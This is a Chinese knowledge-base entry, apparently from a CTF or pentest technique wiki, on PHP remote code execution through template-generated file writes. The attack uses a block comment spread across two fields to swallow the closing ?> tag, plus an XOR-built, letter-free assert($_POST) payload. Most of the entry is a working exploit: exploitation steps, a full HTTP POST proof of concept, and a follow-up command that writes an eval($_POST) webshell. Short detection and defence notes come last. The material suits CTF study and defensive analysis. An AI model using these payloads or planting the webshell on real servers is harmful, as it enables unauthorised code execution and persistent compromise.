---
id: web-php-rce-template-write-cross-field-comment-xor-assert
title: PHP 模板生成文件写入：跨字段注释吞掉 ?> 让 HTML 段落入 PHP 执行，无字母数字 XOR 构造 assert($_POST)
type: scenario
domain: web
path: web/php/rce
technique: php-template-cross-field-comment-escape-xor-assert
tags:
- php
- rce
- comment-escape
- no-alnum
- xor
- file-write
- assert
- template
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1099
  verified_at: '2026-12-13T01:20:50+08:00'
  notes: 已对照原文 simple_bypass 与图05-07核对：user=1)/* 开注释与 punctuation=*/;payload;/* 闭合吞 ?>、md5 文件名写 sandbox、XOR 构造 assert($_POST[_])、post 参数二次写马均与原文一致；未实测
url: /docs/web/php/rce/web-php-rce-template-write-cross-field-comment-xor-assert/
draft: false
kb_aliases:
- 跨字段注释闭合
- 注释吞掉结束标签
- 无字母数字 assert
- XOR 构造 $_POST
- 模板占位符写马
- sandbox 文件写入 getshell
---

## 一句话结论

当应用把多个可控字段填充进 PHP 源码模板并 `file_put_contents` 成可访问的 `.php` 文件时，可用一个字段闭合语法并打开块注释（`1)/*`）、另一个字段闭合注释并注入代码并再次打开注释（`*/;<payload>;/*`），把模板中原本的 `?>` 和后续 HTML 全部注释掉，使整段静态 HTML 落入 PHP 代码上下文；由于字段过滤删除了字母和数字，payload 用异或运算从纯符号字符串构造出 `assert` 与 `$_POST`，实现无字母数字 RCE。

## 原理

- **模板即代码**：应用读取 `template.html`，把 `__USER__`、`__PASS__`、`__WEBSITE__`、`__PUNC__` 等占位符替换为表单字段后写成 `sandbox/<hash>.php`。模板开头是 `$user = ((string)__USER__);` 等 PHP 代码，之后才是 HTML。
- **语法闭合**：`user=1)/*` 使 `$user = ((string)1)/*` —— 先闭合 `(string)` 和语句，再打开块注释；`punctuation=*/;<payload>;/*` 使模板中 `__PUNC__` 处的注释被闭合，随后注入任意 PHP 语句，再重新打开注释，把模板剩余的 `?>`、HTML、桌面图标等内容全部注释掉。注释不可嵌套，但这里一次注释从 user 处开始、在 punctuation 处闭合，恰好覆盖中间所有静态内容。
- **为什么 HTML 段会执行**：原模板在 `?>` 结束 PHP 后输出 HTML；当 `?>` 被块注释吞掉，解析器一直处于 PHP 代码状态，后续 HTML 文本要么被注释、要么按语句解析——可控字段注入的代码因此在 PHP 上下文执行，无需自己写 `<?php`（`<`、`?` 常被过滤）。
- **无字母数字 payload**：过滤规则（如 `preg_replace("/[a-z,A-Z,0-9>\?]/","",...)`）只留下符号与空白。PHP 支持用 `'%01'^'`'` 这类“字符串异或”生成任意字符：`('%01'^'`')` 得到 `a` 等；把多个异或结果拼接成 `assert`，再用 `'_'.('%0D'^']')...` 拼出 `_POST`，`$$__` 取 `$_POST`，`$_($___[_])` 等价于 `assert($_POST['_'])`，从 POST 参数取代码执行。
- **文件写入点**：任意文件写入 + 可预测文件名（`md5(user)`）即可让 payload 落地为可访问 `.php`；即使文件名未知，也可通过模板自身逻辑或响应定位。

## 触发条件

- 应用把多个用户可控字段 str_replace 进 PHP 模板并经 `file_put_contents` 写成 `.php` 文件。
- 至少一个字段能注入 `/*` 打开注释、另一个字段能注入 `*/` 闭合注释（字段长度/字符集过滤不阻止符号）。
- 目标 PHP 版本允许 `assert` 字符串执行（PHP 7 及部分配置；PHP 8 需改用其它代码执行函数），且过滤未删除 `$`、`;`、括号、引号、`^`、`.` 等符号。
- 生成的 `.php` 文件位于 Web 可访问目录。

## 利用步骤

1. 先通过任意文件读取（如 `image=` 参数 `file_get_contents` 后 base64 回显）读出 `index.php` 与 `template.html`，确认占位符替换与写入路径、过滤规则。
2. 分析可注入字段：`user` 用于打开注释，`punctuation` 过滤字母数字但保留符号，用于闭合注释并注入 payload。
3. 构造 POST：`user=1)/*`、`website=`、`pass=aa`（保持合法避免影响）、`punctuation=*/;<xor_payload>;/*`。
4. 提交后服务端生成 `sandbox/<md5(user)>.php` 并返回成功；访问该文件触发 payload。
5. 用 POST 参数 `_` 传入要执行的 PHP 代码（如 `phpinfo();` 验证，或 `file_put_contents('shell.php','<?php eval($_POST[1]);?>');` 落一个常规木马）。
6. 用蚁剑/curl 连接新木马读取 flag。

## PoC

```text
POST /index.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

user=1)/*&pass=aa&website=&punctuation=*/;$_=('%01'^'`').('%13'^'`').('%13'^'`').('%05'^'`').('%12'^'`').('%14'^'`');$__='_'.('%0D'^']').('%2F'^'`').('%0E'^']').('%09'^']');$___=$$__;$_($___[_]);/*
```

```text
# 生成文件的 PHP 上下文（示意）
$user = ((string)1)/*);
$pass = ((string)aa);
...
<a href="#" class="powered_by">*/;$_=...;$_($___[_]);/*</a>
...（后续 HTML 全部被块注释吞掉）
```

```text
# 访问 sandbox/<md5("1)/*")>.php，POST 参数 _ 执行命令：
_=file_put_contents('shell.php','<?php eval($_POST[1]);?>');
```

## 变体与关联

- 变体：若过滤允许字母但限制长度，可改用短标签/反引号/取反等无字母数字构造，见 `[[web-php-rce-no-alnum-backtick-tilde-get-interpolation]]`、`[[web-php-rce-no-alnum-self-increment-variable-function]]`。
- 变体：没有两个可注入字段时，单字段也可尝试 `*/` 或 `?>` 的等价闭合；也可利用 `__WEBSITE__` 等长度更宽的位置承载 payload。
- 关联：`[[web-php-rce-eval-expression-closing-paren-injection]]`（右括号闭合 + 注释的同类语法逃逸，sink 为 eval）、`[[web-php-rce-dedecms-stringmix-xor-get-variable-function-bypass]]`（异或构造超全局变量 + 可变函数调用）、`[[web-php-rce-file-write-to-rce]]` 类文件写入链。
- 边界：生成的 `.php` 不可访问、过滤删除 `$`/`;`/引号、PHP 8 禁用字符串 assert、模板结构不允许注释跨占位符时链不成立；`md5(user)` 文件名需能推算或从响应获取。

## 检测与防御

- 检测：提交内容中出现成对的 `/*` 与 `*/`、`1)/*`、`*/;` 等跨字段注释拼接；生成目录出现内容异常的 PHP 文件；请求参数含大量 `^`、`$`、`%xx` 符号组合。
- 防御：模板文件与用户数据分离（用参数化模板而非字符串替换）；写入前对字段做字符白名单与转义，禁止符号进入生成代码；生成文件不可 Web 访问或强制 `.txt` 后缀；禁用 `assert` 字符串执行与危险函数。
